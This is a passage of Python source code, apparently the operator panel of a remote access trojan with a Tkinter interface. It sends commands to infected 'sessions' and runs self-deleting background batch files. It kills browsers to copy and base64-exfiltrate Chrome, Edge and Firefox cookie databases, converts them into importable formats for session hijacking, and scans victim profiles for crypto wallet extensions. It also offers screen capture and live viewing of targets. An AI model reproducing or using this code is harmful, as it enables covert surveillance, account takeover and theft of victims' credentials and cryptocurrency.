        return list(self.terminal_tabs.keys())[0] if self.terminal_tabs else None
    
    def send_command_from_tab(self, tab_id):
        """Send command from specific tab"""
        if not self.current_session:
            messagebox.showwarning("Warning", "Please select a session first")
            return
        
        if tab_id not in self.terminal_tabs:
            return
        
        tab = self.terminal_tabs[tab_id]
        command = tab['entry'].get().strip()
        if not command:
            return
        
        tab['output'].insert(tk.END, f"\n> {command}\n")
        tab['entry'].delete(0, tk.END)
        
        threading.Thread(target=self._execute_command_for_tab, args=(tab_id, command), daemon=True).start()
    
    def _execute_command_for_tab(self, tab_id, command):
        """Execute command and display in specific tab"""
        result = self.server.send_command(self.current_session, command)
        if result and tab_id in self.terminal_tabs:
            tab = self.terminal_tabs[tab_id]
            self.root.after(0, lambda: tab['output'].insert(tk.END, result + "\n"))
            self.root.after(0, lambda: tab['output'].see(tk.END))
    
    def send_background_from_tab(self, tab_id):
        """Send background command from specific tab"""
        if not self.current_session:
            messagebox.showwarning("Warning", "Please select a session first")
            return
        
        if tab_id not in self.terminal_tabs:
            return
        
        tab = self.terminal_tabs[tab_id]
        command = tab['entry'].get().strip()
        if not command:
            return
        
        import random
        batch_id = random.randint(1000, 9999)
        
        batch_content = f'@echo off\\n{command}\\ndel %~f0'
        cmd1 = f'echo {batch_content.replace("\\n", " & echo ")} > %TEMP%\\bg_{batch_id}.bat'
        cmd2 = f'start /B %TEMP%\\bg_{batch_id}.bat'
        
        tab['output'].insert(tk.END, f"\n🚀 [BACKGROUND] > {command}\n")
        tab['entry'].delete(0, tk.END)
        
        threading.Thread(target=self._execute_background_for_tab, args=(tab_id, cmd1, cmd2), daemon=True).start()
    
    def _execute_background_for_tab(self, tab_id, cmd1, cmd2):
        """Execute background command for specific tab"""
        import time
        
        result1 = self.server.send_command(self.current_session, cmd1, timeout=3)
        time.sleep(0.5)
        result2 = self.server.send_command(self.current_session, cmd2, timeout=3)
        
        if tab_id in self.terminal_tabs:
            tab = self.terminal_tabs[tab_id]
            self.root.after(0, lambda: tab['output'].insert(tk.END, "[✓] Background command started\n"))
            self.root.after(0, lambda: tab['output'].see(tk.END))
    
    def clear_tab_output(self, tab_id):
        """Clear a specific tab's output"""
        if tab_id in self.terminal_tabs:
            self.terminal_tabs[tab_id]['output'].delete(1.0, tk.END)
    
    def log_output(self, text):
        """Add text to current active tab"""
        tab_id = self.get_current_tab_id()
        if tab_id and tab_id in self.terminal_tabs:
            output_text = self.terminal_tabs[tab_id]['output']
            output_text.insert(tk.END, text)
            output_text.see(tk.END)
    
    def grab_chrome_cookies(self):
        """Grab Chrome cookies"""
        if not self.current_session:
            messagebox.showwarning("Warning", "Please select a session first")
            return
        
        response = messagebox.askyesno("Cookie Grabber",
            "Chrome cookies are encrypted. This tool will:\n\n"
            "✅ Download cookie structure (domains, names, expiration)\n"
            "❌ Cookie VALUES will be empty (encrypted by Windows)\n\n"
            "Note: Cookie values can only be decrypted on the target machine\n"
            "while the user is logged in.\n\n"
            "Continue anyway?")
        
        if not response:
            return
        
        self.log_output("\n[*] Grabbing Chrome cookies...\n")
        self.log_output("[i] Note: Cookie values will be encrypted/empty\n")
        
        if not os.path.exists('downloads'):
            os.makedirs('downloads')
        
        target_ip = self.server.sessions[self.current_session]['address'][0]
        filename = f"chrome_cookies_{target_ip}.db"
        
        commands = [
            'taskkill /F /IM chrome.exe',
            f'copy "%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\Network\\Cookies" %TEMP%\\chrome_cookies.db',
            'powershell -Command "[Convert]::ToBase64String([IO.File]::ReadAllBytes(\\"$env:TEMP\\chrome_cookies.db\\"))"'
        ]
        
        threading.Thread(target=self._grab_browser_data, 
                        args=("Chrome", commands, filename), daemon=True).start()
    
    def grab_edge_cookies(self):
        """Grab Edge cookies"""
        if not self.current_session:
            messagebox.showwarning("Warning", "Please select a session first")
            return
        
        response = messagebox.askyesno("Cookie Grabber",
            "Edge cookies are encrypted. This tool will:\n\n"
            "✅ Download cookie structure (domains, names, expiration)\n"
            "❌ Cookie VALUES will be empty (encrypted by Windows)\n\n"
            "Note: Cookie values can only be decrypted on the target machine\n"
            "while the user is logged in.\n\n"
            "Continue anyway?")
        
        if not response:
            return
        
        self.log_output("\n[*] Grabbing Edge cookies...\n")
        self.log_output("[i] Note: Cookie values will be encrypted/empty\n")
        
        if not os.path.exists('downloads'):
            os.makedirs('downloads')
        
        target_ip = self.server.sessions[self.current_session]['address'][0]
        filename = f"edge_cookies_{target_ip}.db"
        
        commands = [
            'taskkill /F /IM msedge.exe',
            f'copy "%LOCALAPPDATA%\\Microsoft\\Edge\\User Data\\Default\\Network\\Cookies" %TEMP%\\edge_cookies.db',
            'powershell -Command "[Convert]::ToBase64String([IO.File]::ReadAllBytes(\\"$env:TEMP\\edge_cookies.db\\"))"'
        ]
        
        threading.Thread(target=self._grab_browser_data, 
                        args=("Edge", commands, filename), daemon=True).start()
    
    def grab_firefox_cookies(self):
        """Grab Firefox cookies"""
        if not self.current_session:
            messagebox.showwarning("Warning", "Please select a session first")
            return
        
        self.log_output("\n[*] Grabbing Firefox cookies...\n")
        
        if not os.path.exists('downloads'):
            os.makedirs('downloads')
        
        target_ip = self.server.sessions[self.current_session]['address'][0]
        filename = f"firefox_cookies_{target_ip}.sqlite"
        
        commands = [
            'taskkill /F /IM firefox.exe',
            'powershell -Command "Copy-Item \\"$env:APPDATA\\Mozilla\\Firefox\\Profiles\\*.default*\\cookies.sqlite\\" \\"$env:TEMP\\firefox_cookies.sqlite\\""',
            'powershell -Command "[Convert]::ToBase64String([IO.File]::ReadAllBytes(\\"$env:TEMP\\firefox_cookies.sqlite\\"))"'
        ]
        
        threading.Thread(target=self._grab_browser_data, 
                        args=("Firefox", commands, filename), daemon=True).start()
    
    def grab_all_cookies(self):
        """Grab cookies from all browsers"""
        if not self.current_session:
            messagebox.showwarning("Warning", "Please select a session first")
            return
        
        self.log_output("\n[*] Grabbing cookies from ALL browsers...\n")
        
        self.grab_chrome_cookies()
        self.root.after(2000, self.grab_edge_cookies)
        self.root.after(4000, self.grab_firefox_cookies)
    
    def _grab_browser_data(self, browser_name, commands, filename):
        """Execute browser data grabbing commands and auto-convert to JSON/Netscape"""
        try:
            # Step 1: Kill browser
            self.root.after(0, lambda: self.log_output(f"[+] Closing {browser_name}...\n"))
            result = self.server.send_command(self.current_session, commands[0])
            
            # Step 2: Copy cookies
            self.root.after(0, lambda: self.log_output(f"[+] Copying {browser_name} cookies...\n"))
            result = self.server.send_command(self.current_session, commands[1])
            
            if "copied" in result.lower() or "1 file" in result.lower():
                # Step 3: Get base64 encoded data
                self.root.after(0, lambda: self.log_output(f"[+] Downloading {browser_name} cookies...\n"))
                result = self.server.send_command(self.current_session, commands[2], large_data=True)
                
                # Decode and save
                if result and len(result) > 100:
                    try:
                        # Clean the base64 string
                        base64_data = result.strip()
                        
                        # Decode from base64
                        file_data = base64.b64decode(base64_data)
                        
                        # Save temporary .db file
                        temp_db_path = os.path.join('downloads', filename)
                        with open(temp_db_path, 'wb') as f:
                            f.write(file_data)
                        
                        self.root.after(0, lambda: self.log_output(f"[+] Converting to JSON and Netscape formats...\n"))
                        
                        # Auto-convert to JSON and Netscape formats
                        self._auto_convert_cookies(temp_db_path, browser_name)
                        
                    except Exception as e:
                        self.root.after(0, lambda: self.log_output(f"[!] Error processing {browser_name} cookies: {str(e)}\n"))
                else:
                    self.root.after(0, lambda: self.log_output(f"[!] No {browser_name} cookies data received\n"))
            else:
                self.root.after(0, lambda: self.log_output(f"[!] {browser_name} cookies not found or browser not installed\n"))
                
        except Exception as e:
            self.root.after(0, lambda: self.log_output(f"[!] Error grabbing {browser_name} cookies: {str(e)}\n"))
    
    def _auto_convert_cookies(self, db_path, browser_name):
        """Automatically convert cookie database to JSON and Netscape formats, then delete .db"""
        try:
            # Determine browser type
            if 'firefox' in db_path.lower():
                cookies = self.parse_firefox_cookies(db_path)
            else:
                cookies = self.parse_chrome_cookies(db_path)
            
            if not cookies:
                self.root.after(0, lambda: self.log_output(f"[!] No cookies found in database\n"))
                # Delete the .db file even if empty
                if os.path.exists(db_path):
                    os.remove(db_path)
                return
            
            # Generate output filenames (without .db extension)
            base_name = os.path.splitext(db_path)[0]
            json_path = base_name + ".json"
            netscape_path = base_name + "_netscape.txt"
            
            # Save as JSON (EditThisCookie format)
            with open(json_path, 'w', encoding='utf-8') as f:
                json.dump(cookies, f, indent=2, ensure_ascii=False)
            
            # Save as Netscape HTTP Cookie File format
            with open(netscape_path, 'w', encoding='utf-8') as f:
                f.write("# Netscape HTTP Cookie File\n")
                f.write("# https://curl.haxx.se/rfc/cookie_spec.html\n")
                f.write("# This is a generated file! Do not edit.\n\n")
                
                for cookie in cookies:
                    domain = cookie.get('domain', '')
                    flag = "TRUE" if domain.startswith('.') else "FALSE"
                    path = cookie.get('path', '/')
                    secure = "TRUE" if cookie.get('secure', False) else "FALSE"
                    
                    # Get expiration as integer timestamp
                    if cookie.get('session'):
                        expiration = "0"  # Session cookies
                    else:
                        exp_date = cookie.get('expirationDate')
                        if exp_date:
                            expiration = str(int(exp_date))
                        else:
                            expiration = "0"
                    
                    name = cookie.get('name', '')
                    value = cookie.get('value', '')
                    
                    # Netscape format: domain	flag	path	secure	expiration	name	value
                    f.write(f"{domain}\t{flag}\t{path}\t{secure}\t{expiration}\t{name}\t{value}\n")
            
            # Delete the temporary .db file
            if os.path.exists(db_path):
                os.remove(db_path)
                self.root.after(0, lambda: self.log_output(f"[i] Temporary database file removed\n"))
            
            # Show success message
            self.root.after(0, lambda: self.log_output(f"[✓] {browser_name} cookies converted successfully!\n"))
            self.root.after(0, lambda: self.log_output(f"    JSON: {os.path.basename(json_path)}\n"))
            self.root.after(0, lambda: self.log_output(f"    Netscape: {os.path.basename(netscape_path)}\n"))
            self.root.after(0, lambda: self.log_output(f"    Total: {len(cookies)} cookies\n\n"))
            
            self.root.after(0, lambda: messagebox.showinfo("Success", 
                f"{browser_name} Cookies Downloaded & Converted!\n\n"
                f"✅ JSON Format: {os.path.basename(json_path)}\n"
                f"✅ Netscape Format: {os.path.basename(netscape_path)}\n\n"
                f"Total Cookies: {len(cookies)}\n\n"
                f"Files saved in: downloads/"))
            
        except Exception as e:
            self.root.after(0, lambda: self.log_output(f"[!] Error converting cookies: {str(e)}\n"))
            # Try to delete .db file even on error
            try:
                if os.path.exists(db_path):
                    os.remove(db_path)
            except:
                pass
    
    def convert_cookies_dialog(self):
        """Open dialog to convert cookie database to JSON/Netscape/TXT"""
        file_path = filedialog.askopenfilename(
            title="Select Cookie Database File",
            initialdir="downloads",
            filetypes=[
                ("Database Files", "*.db *.sqlite"),
                ("All Files", "*.*")
            ]
        )
        
        if file_path:
            threading.Thread(target=self.convert_cookies, args=(file_path,), daemon=True).start()
    
    def convert_cookies(self, db_path):
        """Convert cookie database to JSON, Netscape, and TXT formats"""
        try:
            self.root.after(0, lambda: self.log_output(f"\n[*] Converting {os.path.basename(db_path)}...\n"))
            
            # Determine browser type
            if 'firefox' in db_path.lower():
                cookies = self.parse_firefox_cookies(db_path)
            else:
                cookies = self.parse_chrome_cookies(db_path)
            
            if not cookies:
                self.root.after(0, lambda: self.log_output(f"[!] No cookies found in database\n"))
                return
            
            # Generate output filenames
            base_name = os.path.splitext(db_path)[0]
            json_path = base_name + ".json"
            netscape_path = base_name + "_netscape.txt"
            txt_path = base_name + ".txt"
            
            # Save as JSON (EditThisCookie format)
            with open(json_path, 'w', encoding='utf-8') as f:
                json.dump(cookies, f, indent=2, ensure_ascii=False)
            
            # Save as Netscape HTTP Cookie File format
            with open(netscape_path, 'w', encoding='utf-8') as f:
                f.write("# Netscape HTTP Cookie File\n")
                f.write("# https://curl.haxx.se/rfc/cookie_spec.html\n")
                f.write("# This is a generated file! Do not edit.\n\n")
                
                for cookie in cookies:
                    domain = cookie.get('domain', '')
                    flag = "TRUE" if domain.startswith('.') else "FALSE"
                    path = cookie.get('path', '/')
                    secure = "TRUE" if cookie.get('secure', False) else "FALSE"
                    
                    # Get expiration as integer timestamp
                    if cookie.get('session'):
                        expiration = "0"  # Session cookies
                    else:
                        exp_date = cookie.get('expirationDate')
                        if exp_date:
                            expiration = str(int(exp_date))
                        else:
                            expiration = "0"
                    
                    name = cookie.get('name', '')
                    value = cookie.get('value', '')
                    
                    # Netscape format: domain	flag	path	secure	expiration	name	value
                    f.write(f"{domain}\t{flag}\t{path}\t{secure}\t{expiration}\t{name}\t{value}\n")
            
            # Save as TXT (Human-readable format)
            with open(txt_path, 'w', encoding='utf-8') as f:
                f.write(f"Cookie Report - {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
                f.write("=" * 80 + "\n\n")
                f.write(f"Total Cookies: {len(cookies)}\n\n")
                f.write("=" * 80 + "\n\n")
                
                for i, cookie in enumerate(cookies, 1):
                    f.write(f"Cookie #{i}\n")
                    f.write("-" * 80 + "\n")
                    f.write(f"Domain: {cookie.get('domain', 'N/A')}\n")
                    f.write(f"Name: {cookie.get('name', 'N/A')}\n")
                    f.write(f"Value: {cookie.get('value', 'N/A')[:100]}{'...' if len(cookie.get('value', '')) > 100 else ''}\n")
                    f.write(f"Path: {cookie.get('path', 'N/A')}\n")
                    
                    if cookie.get('session'):
                        f.write(f"Expires: Session cookie\n")
                    else:
                        exp_date = cookie.get('expirationDate')
                        if exp_date:
                            from datetime import datetime as dt
                            exp_str = dt.fromtimestamp(exp_date).strftime('%Y-%m-%d %H:%M:%S')
                            f.write(f"Expires: {exp_str}\n")
                    
                    f.write(f"Secure: {cookie.get('secure', False)}\n")
                    f.write(f"HttpOnly: {cookie.get('httpOnly', False)}\n")
                    f.write(f"SameSite: {cookie.get('sameSite', 'None')}\n")
                    f.write(f"HostOnly: {cookie.get('hostOnly', False)}\n")
                    f.write("\n")
            
            self.root.after(0, lambda: self.log_output(f"[✓] Converted to JSON: {json_path}\n"))
            self.root.after(0, lambda: self.log_output(f"[✓] Converted to Netscape: {netscape_path}\n"))
            self.root.after(0, lambda: self.log_output(f"[✓] Converted to TXT: {txt_path}\n"))
            self.root.after(0, lambda: messagebox.showinfo("Success", 
                f"Cookies converted successfully!\n\n"
                f"JSON: {json_path}\n"
                f"Netscape: {netscape_path}\n"
                f"TXT: {txt_path}\n\n"
                f"Total cookies: {len(cookies)}"))
            
        except Exception as e:
            self.root.after(0, lambda: self.log_output(f"[!] Error converting cookies: {str(e)}\n"))
            self.root.after(0, lambda: messagebox.showerror("Error", f"Failed to convert cookies:\n{str(e)}"))
    
    def parse_chrome_cookies(self, db_path):
        """Parse Chrome/Edge cookie database to EditThisCookie format"""
        cookies = []
        try:
            conn = sqlite3.connect(db_path)
            cursor = conn.cursor()
            
            # Get all cookie fields including sameSite
            cursor.execute("""
                SELECT host_key, name, value, path, expires_utc, is_secure, is_httponly, samesite
                FROM cookies
            """)
            
            for row in cursor.fetchall():
                host_key = row[0]
                expires_utc = row[4]
                samesite_value = row[7] if len(row) > 7 else -1
                
                # Convert Chrome timestamp (microseconds since 1601) to Unix timestamp
                if expires_utc and expires_utc > 0:
                    # Chrome uses microseconds since Windows epoch (1601-01-01)
                    # Convert to Unix timestamp (seconds since 1970-01-01)
                    unix_timestamp = (expires_utc / 1000000.0) - 11644473600
                    expiration_date = unix_timestamp
                    is_session = False
                else:
                    expiration_date = None
                    is_session = True
                
                # Map samesite values: -1=unspecified/null, 0=no_restriction, 1=lax, 2=strict
                sameSite_map = {
                    -1: "unspecified",
                    0: "no_restriction",
                    1: "lax",
                    2: "strict"
                }
                sameSite = sameSite_map.get(samesite_value, "unspecified")
                
                # Determine if hostOnly (true if host doesn't start with .)
                hostOnly = not host_key.startswith('.')
                
                cookie = {
                    "domain": host_key,
                    "expirationDate": expiration_date if not is_session else None,
                    "hostOnly": hostOnly,
                    "httpOnly": bool(row[6]),
                    "name": row[1],
                    "path": row[3],
                    "sameSite": sameSite,
                    "secure": bool(row[5]),
                    "session": is_session,
                    "storeId": "0",
                    "value": row[2]
                }
                
                # Remove None values for compatibility
                cookie = {k: v for k, v in cookie.items() if v is not None}
                
                cookies.append(cookie)
            
            conn.close()
        except Exception as e:
            print(f"Error parsing Chrome cookies: {e}")
        
        return cookies
    
    def parse_firefox_cookies(self, db_path):
        """Parse Firefox cookie database to EditThisCookie format"""
        cookies = []
        try:
            conn = sqlite3.connect(db_path)
            cursor = conn.cursor()
            
            cursor.execute("""
                SELECT host, name, value, path, expiry, isSecure, isHttpOnly, sameSite
                FROM moz_cookies
            """)
            
            for row in cursor.fetchall():
                host = row[0]
                expiry = row[4]
                samesite_value = row[7] if len(row) > 7 else 0
                
                # Firefox expiry is already Unix timestamp (seconds)
                if expiry and expiry > 0:
                    expiration_date = float(expiry)
                    is_session = False
                else:
                    expiration_date = None
                    is_session = True
                
                # Firefox sameSite: 0=no_restriction, 1=lax, 2=strict
                sameSite_map = {
                    0: "no_restriction",
                    1: "lax",
                    2: "strict"
                }
                sameSite = sameSite_map.get(samesite_value, "unspecified")
                
                # Determine if hostOnly
                hostOnly = not host.startswith('.')
                
                cookie = {
                    "domain": host,
                    "expirationDate": expiration_date if not is_session else None,
                    "hostOnly": hostOnly,
                    "httpOnly": bool(row[6]),
                    "name": row[1],
                    "path": row[3],
                    "sameSite": sameSite,
                    "secure": bool(row[5]),
                    "session": is_session,
                    "storeId": "0",
                    "value": row[2]
                }
                
                # Remove None values for compatibility
                cookie = {k: v for k, v in cookie.items() if v is not None}
                
                cookies.append(cookie)
            
            conn.close()
        except Exception as e:
            print(f"Error parsing Firefox cookies: {e}")
        
        return cookies
    
    def chrome_time_to_date(self, chrome_time):
        """Convert Chrome timestamp to readable date"""
        if chrome_time == 0:
            return "Session"
        try:
            # Chrome stores time as microseconds since 1601-01-01
            import datetime
            epoch_start = datetime.datetime(1601, 1, 1)
            delta = datetime.timedelta(microseconds=chrome_time)
            return (epoch_start + delta).strftime("%Y-%m-%d %H:%M:%S")
        except:
            return "Invalid Date"
    
    def unix_time_to_date(self, unix_time):
        """Convert Unix timestamp to readable date"""
        if unix_time == 0:
            return "Session"
        try:
            return datetime.fromtimestamp(unix_time).strftime("%Y-%m-%d %H:%M:%S")
        except:
            return "Invalid Date"
    
    def copy_extension_command(self, browser):
        """Copy extension directory command to clipboard and show it"""
        commands = {
            "Chrome": 'dir "%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\Extensions"',
            "Edge": 'dir "%LOCALAPPDATA%\\Microsoft\\Edge\\User Data\\Default\\Extensions"',
            "Firefox": 'dir "%APPDATA%\\Mozilla\\Firefox\\Profiles\\*.default*\\extensions"'
        }
        
        if browser in commands:
            cmd = commands[browser]
            
            # Copy to clipboard
            try:
                self.root.clipboard_clear()
                self.root.clipboard_append(cmd)
                self.root.update()
            except:
                pass
            
            # Show in terminal and command box
            self.log_output(f"\n[📋] {browser} Extensions Command:\n")
            self.log_output(f"{cmd}\n\n")
            self.log_output(f"[✓] Command copied to clipboard! Paste in command box below.\n")
            
            # Auto-paste in command box
            self.cmd_entry.delete(0, tk.END)
            self.cmd_entry.insert(0, cmd)
            
            messagebox.showinfo("Command Copied", 
                f"{browser} Extensions Command:\n\n"
                f"{cmd}\n\n"
                f"✓ Copied to clipboard\n"
                f"✓ Pasted in command box\n\n"
                f"Just press Enter or click Send!")
    
    def show_all_extension_commands(self):
        """Show all browser extension commands"""
        self.log_output("\n" + "="*80 + "\n")
        self.log_output("BROWSER EXTENSIONS COMMANDS\n")
        self.log_output("="*80 + "\n\n")
        
        commands = {
            "Chrome": 'dir "%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\Extensions"',
            "Edge": 'dir "%LOCALAPPDATA%\\Microsoft\\Edge\\User Data\\Default\\Extensions"',
            "Firefox": 'dir "%APPDATA%\\Mozilla\\Firefox\\Profiles\\*.default*\\extensions"'
        }
        
        for browser, cmd in commands.items():
            self.log_output(f"📌 {browser}:\n")
            self.log_output(f"   {cmd}\n\n")
        
        self.log_output("="*80 + "\n")
        self.log_output("[!] Copy and paste any command above to see installed extensions\n\n")
        
        # Show in popup too
        msg = "BROWSER EXTENSIONS COMMANDS:\n\n"
        msg += "Chrome:\n"
        msg += commands["Chrome"] + "\n\n"
        msg += "Edge:\n"
        msg += commands["Edge"] + "\n\n"
        msg += "Firefox:\n"
        msg += commands["Firefox"] + "\n\n"
        msg += "Copy and paste in command box to run!"
        
        messagebox.showinfo("All Extension Commands", msg)
    
    # ========== CRYPTO WALLET SCANNER WITH EXTENSION NAME DETECTION ==========
    
    WALLET_EXTENSIONS = {
        'hnfanknocfeofbddgcijnmhnfnkdnaad': 'Coinbase',
        'nkbihfbeogaeaoehlefnkodbefgpgknn': 'Metamask',
        'lgmpcpglpngdoalbgeoldeajfclnhafa': 'SafePal',
        'acmacodkjbdgmoleebolmdjonilkdbch': 'Rabby',
        'mcohilncbfahbmgdjkbpemcciiolgcge': 'OKX',
        'bfnaelmomeimhlpmgjnjophhpkkoljpa': 'Phantom',
        'opcgpfmipidbgpenhmajoajpbobppdil': 'Slush',
        'khpkpbbcccdmmclmpigdgddabeilkdpd': 'Suiet',
        'dmkamcknogkgcdfhhbddcghachkejeap': 'Keplr',
        'egjidjbpglichdcondbcbdnbeeppgdph': 'Trust Wallet',
        'bhhhlbepdkbapadjdnnojkbgioiodbic': 'Solflare',
        'ppbibelpcjmhbdihakflkdcoccbgbkpo': 'UniSat'
    }
    
    def get_extension_name_from_manifest(self, session_id, profile_path, ext_id):
        """Get real extension name from manifest.json using PowerShell"""
        # Use direct path with proper quoting - no environment variables
        # Get version folder first
        get_version_cmd = f'dir /B "{profile_path}\\Extensions\\{ext_id}"'
        version_result = self.server.send_command(session_id, get_version_cmd, timeout=3)
        
        if not version_result or not version_result.strip():
            return None
        
        # Get first version folder (usually only one)
        version = None
        for line in version_result.strip().split('\n'):
            line = line.strip()
            if line and len(line) < 50 and not line.lower().startswith('temp'):
                version = line
                break
        
        if not version:
            return None
        
        # Now read the manifest.json with proper escaping
        manifest_path = f"{profile_path}\\Extensions\\{ext_id}\\{version}\\manifest.json"
        
        # Method 1: Try to get just the name line with findstr (simple and reliable)
        try:
            findstr_cmd = f'type "{manifest_path}" | findstr /C:"\\"name\\""'
            result = self.server.send_command(session_id, findstr_cmd, timeout=3)
            
            if result and '"name"' in result:
                # Extract name from line like:   "name": "Extension Name",
                import re
                # Get first "name" match (not "short_name" or "app_name")
                for line in result.split('\n'):
                    if '"name"' in line and '"short_name"' not in line and '"app' not in line.lower():
                        match = re.search(r'"name"\s*:\s*"([^"]+)"', line)
                        if match:
                            return match.group(1)
        except:
            pass
        
        # Method 2: Fallback - Use PowerShell with proper escaping
        try:
            # Escape the path properly for PowerShell
            ps_manifest = manifest_path.replace("'", "''")  # Escape single quotes
            ps_cmd = f"$content = Get-Content -Path '{ps_manifest}' -Raw -ErrorAction SilentlyContinue; if ($content) {{ $json = $content | ConvertFrom-Json -ErrorAction SilentlyContinue; if ($json.name) {{ Write-Output $json.name }} }}"
            
            result = self.server.send_command(session_id, f'powershell -Command "{ps_cmd}"', timeout=5)
            if result and result.strip():
                lines = [line.strip() for line in result.split('\n') if line.strip()]
                for line in lines:
                    if line and 'error' not in line.lower() and 'cannot' not in line.lower() and len(line) < 100:
                        return line
        except:
            pass
        
        return None
    
    def scan_crypto_wallets(self):
        """Scan for crypto wallets across all Chrome profiles with real names"""
        if not self.current_session:
            messagebox.showwarning("Warning", "Please select a session first")
            return
        
        self.log_output("\n💰 [*] Scanning for crypto wallets across ALL profiles...\n")
        threading.Thread(target=self._scan_wallets_thread, daemon=True).start()
    
    def _scan_wallets_thread(self):
        """Background thread for wallet scanning"""
        session_id = self.current_session
        found_wallets = []
        
        # Get all Chrome profiles
        profiles_cmd = 'dir /B /AD "%LOCALAPPDATA%\\Google\\Chrome\\User Data" 2>nul | findstr /R "^Default$ ^Profile"'
        profiles_result = self.server.send_command(session_id, profiles_cmd, timeout=10)
        
        chrome_profiles = ['Default']
        if profiles_result and profiles_result.strip():
            profiles = [p.strip() for p in profiles_result.split('\n') if p.strip()]
            for profile in profiles:
                if profile.startswith('Profile') or profile == 'Default':
                    if profile not in chrome_profiles:
                        chrome_profiles.append(profile)
        
        self.root.after(0, lambda: self.log_output(f"   📂 Found {len(chrome_profiles)} Chrome profile(s): {', '.join(chrome_profiles)}\n\n"))
        
        # Scan each profile
        for profile in chrome_profiles:
            profile_path = f"%LOCALAPPDATA%\\Google\\Chrome\\User Data\\{profile}"
            cmd_list = f'dir /B "{profile_path}\\Extensions" 2>nul'
            result = self.server.send_command(session_id, cmd_list, timeout=10)
            
            if result and result.strip():
                extensions = [ext.strip() for ext in result.split('\n') if ext.strip() and len(ext.strip()) == 32]
                
                for ext_id in extensions:
                    if ext_id in self.WALLET_EXTENSIONS:
                        wallet_name = self.WALLET_EXTENSIONS[ext_id]
                        
                        # Get real name from manifest.json
                        real_name = self.get_extension_name_from_manifest(session_id, profile_path, ext_id)
                        display_name = real_name if real_name else wallet_name
                        
                        found_wallets.append({
                            'name': display_name,
                            'id': ext_id,
                            'profile': profile,
                            'known': True
                        })
                        
                        self.root.after(0, lambda n=display_name, p=profile: 
                                      self.log_output(f"   ✅ {n:<25} [{p}]\n"))
        
        if found_wallets:
            self.root.after(0, lambda: self.log_output(f"\n💰 [+] Total: {len(found_wallets)} crypto wallet(s) found!\n\n"))
        else:
            self.root.after(0, lambda: self.log_output("💰 [!] No crypto wallets found\n\n"))
    
    def scan_all_extensions(self):
        """Scan ALL browser extensions (not just wallets) and show real names"""
        if not self.current_session:
            messagebox.showwarning("Warning", "Please select a session first")
            return
        
        self.log_output("\n📦 [*] Scanning ALL browser extensions with name detection...\n")
        threading.Thread(target=self._scan_all_extensions_thread, daemon=True).start()
    
    def _scan_all_extensions_thread(self):
        """Background thread for scanning all extensions"""
        session_id = self.current_session
        all_extensions = []
        
        # Get all Chrome profiles
        profiles_cmd = 'dir /B /AD "%LOCALAPPDATA%\\Google\\Chrome\\User Data" 2>nul | findstr /R "^Default$ ^Profile"'
        profiles_result = self.server.send_command(session_id, profiles_cmd, timeout=10)
        
        chrome_profiles = ['Default']
        if profiles_result and profiles_result.strip():
            profiles = [p.strip() for p in profiles_result.split('\n') if p.strip()]
            for profile in profiles:
                if profile.startswith('Profile') or profile == 'Default':
                    if profile not in chrome_profiles:
                        chrome_profiles.append(profile)
        
        self.root.after(0, lambda: self.log_output(f"   📂 Scanning {len(chrome_profiles)} Chrome profile(s)...\n\n"))
        
        # Scan each profile
        for profile in chrome_profiles:
            profile_path = f"%LOCALAPPDATA%\\Google\\Chrome\\User Data\\{profile}"
            cmd_list = f'dir /B "{profile_path}\\Extensions" 2>nul'
            result = self.server.send_command(session_id, cmd_list, timeout=10)
            
            if result and result.strip():
                extensions = [ext.strip() for ext in result.split('\n') if ext.strip() and len(ext.strip()) == 32]
                
                self.root.after(0, lambda p=profile, c=len(extensions): 
                              self.log_output(f"   📂 Profile: {p} ({c} extensions)\n"))
                
                for ext_id in extensions:
                    # Get real name from manifest.json
                    real_name = self.get_extension_name_from_manifest(session_id, profile_path, ext_id)
                    
                    # Check if it's a known wallet
                    is_wallet = ext_id in self.WALLET_EXTENSIONS
                    wallet_label = f" 💰 [{self.WALLET_EXTENSIONS[ext_id]}]" if is_wallet else ""
                    
                    display_name = real_name if real_name else "Unknown"
                    
                    all_extensions.append({
                        'name': display_name,
                        'id': ext_id,
                        'profile': profile,
                        'is_wallet': is_wallet
                    })
                    
                    icon = "💰" if is_wallet else "📦"
                    self.root.after(0, lambda i=icon, n=display_name, e=ext_id, w=wallet_label: 
                                  self.log_output(f"      {i} {n}{w}\n         ID: {e}\n"))
                
                self.root.after(0, lambda: self.log_output("\n"))
        
        wallet_count = sum(1 for e in all_extensions if e['is_wallet'])
        self.root.after(0, lambda: self.log_output(f"="*80 + "\n"))
        self.root.after(0, lambda: self.log_output(f"📊 SUMMARY:\n"))
        self.root.after(0, lambda: self.log_output(f"   Total Extensions: {len(all_extensions)}\n"))
        self.root.after(0, lambda: self.log_output(f"   💰 Crypto Wallets: {wallet_count}\n"))
        self.root.after(0, lambda: self.log_output(f"   📦 Other Extensions: {len(all_extensions) - wallet_count}\n"))
        self.root.after(0, lambda: self.log_output("="*80 + "\n\n"))
    
    def show_tracked_wallets(self):
        """Show list of tracked crypto wallet extensions"""
        self.log_output("\n" + "="*80 + "\n")
        self.log_output("💰 TRACKED CRYPTO WALLET EXTENSIONS\n")
        self.log_output("="*80 + "\n\n")
        
        for ext_id, wallet_name in self.WALLET_EXTENSIONS.items():
            self.log_output(f"   ✅ {wallet_name:<20} | {ext_id}\n")
        
        self.log_output("\n" + "="*80 + "\n")
        self.log_output(f"[i] Total: {len(self.WALLET_EXTENSIONS)} wallet extensions tracked\n\n")
        
        # Show in popup
        msg = "TRACKED CRYPTO WALLETS:\n\n"
        for wallet_name in self.WALLET_EXTENSIONS.values():
            msg += f"✅ {wallet_name}\n"
        msg += f"\nTotal: {len(self.WALLET_EXTENSIONS)} wallets"
        
        messagebox.showinfo("Tracked Wallets", msg)
    
    def view_screen(self):
        """View target screen (single screenshot)"""
        if not self.current_session:
            messagebox.showwarning("Warning", "Please select a session first")
            return
        
        self.log_output("\n[*] Capturing screen...\n")
        threading.Thread(target=self._capture_and_display_screen, daemon=True).start()
    
    def live_view(self):
        """Start live screen viewing (continuous streaming)"""
        if not self.current_session:
            messagebox.showwarning("Warning", "Please select a session first")
            return
        
        self.log_output("\n[*] Starting live view...\n")
        LiveViewWindow(self.root, self, self.current_session)
    
    def take_screenshot(self):
        """Take screenshot and save to file"""
        if not self.current_session:
            messagebox.showwarning("Warning", "Please select a session first")
            return
        
        self.log_output("\n[*] Taking screenshot...\n")
